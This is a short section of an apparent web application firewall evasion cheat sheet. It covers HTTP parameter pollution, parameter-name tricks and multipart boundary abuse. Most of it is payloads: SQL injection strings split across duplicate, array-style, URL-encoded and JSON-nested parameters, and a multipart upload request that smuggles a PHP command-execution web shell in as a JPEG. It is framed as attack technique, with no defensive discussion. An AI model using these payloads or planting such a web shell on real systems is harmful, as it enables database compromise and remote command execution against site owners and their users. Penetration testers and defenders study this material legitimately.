# Parameter-Layer Bypass
## 3.1 Parameter pollution (HPP)

Different frameworks handle duplicate parameters differently:

```
original: ?id=1' OR '1'='1
HPP:  ?id=1&id=' OR '1'='1

# ASP/IIS: concatenates → "1,' OR '1'='1"
# PHP: takes the last one → "' OR '1'='1"
# Python/Flask: takes the first one → "1"
# Java: takes the first one → "1"
```

If the WAF checks the first value while the backend uses the last value → bypass.

## 3.2 Parameter-name variants

```
# array syntax
id[]=1' OR '1'='1
id[0]=1&id[1]=' OR '1'='1

# differently encoded parameter names
%69%64=1' OR '1'='1  (URL-encoded 'id')

# JSON nesting
{"user":{"name":"admin' OR '1'='1"}}
```

## 3.3 Multipart boundary abuse

```http
POST /upload HTTP/1.1
Content-Type: multipart/form-data; boundary=----BOUNDARY

------BOUNDARY
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg

<?php system($_GET['cmd']); ?>
------BOUNDARY--
```

The WAF may only inspect the declared Content-Type without parsing the actual content.
